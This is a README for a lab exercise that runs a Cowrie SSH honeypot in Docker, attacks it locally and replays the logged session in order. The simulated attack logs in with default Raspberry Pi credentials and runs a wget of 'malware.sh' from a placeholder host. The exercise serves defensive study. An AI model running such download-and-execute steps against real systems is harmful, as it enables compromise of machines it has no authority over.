# Attack Replay Theater: Week 1

Goal: attack your own honeypot and print the session in the correct order.
Keep it lab-only (local VM, NAT or host-only network). Do not port-forward it.

## 0. Test the code without Docker
    python3 ingest/ingest.py sample/cowrie.json
    python3 ingest/show_session.py demo01
    rm replay.db

## 1. Setup (Ubuntu VM)
    sudo apt update && sudo apt install -y docker.io docker-compose-v2 python3 git
    mkdir -p data/log data/downloads data/tty
    chmod 777 data/log data/downloads data/tty   # lab only, lets the container write
    sudo docker compose up -d
    sudo docker compose logs -f                  # wait until it is ready, then Ctrl+C

## 2. Attack it
    ssh -p 2222 pi@localhost      # try a wrong password, then: raspberry
    wget http://example.com/malware.sh
    chmod +x malware.sh
    exit

## 3. Read the attack
    python3 ingest/ingest.py
    python3 ingest/show_session.py               # list sessions
    python3 ingest/show_session.py <session_id>

## Done when
The printed session matches the order in data/log/cowrie.json.
"# trapx-honeypot-threat-intelligence-replay-theater" 
"# trapx-honeypot-threat-intelligence-replay-theater" 
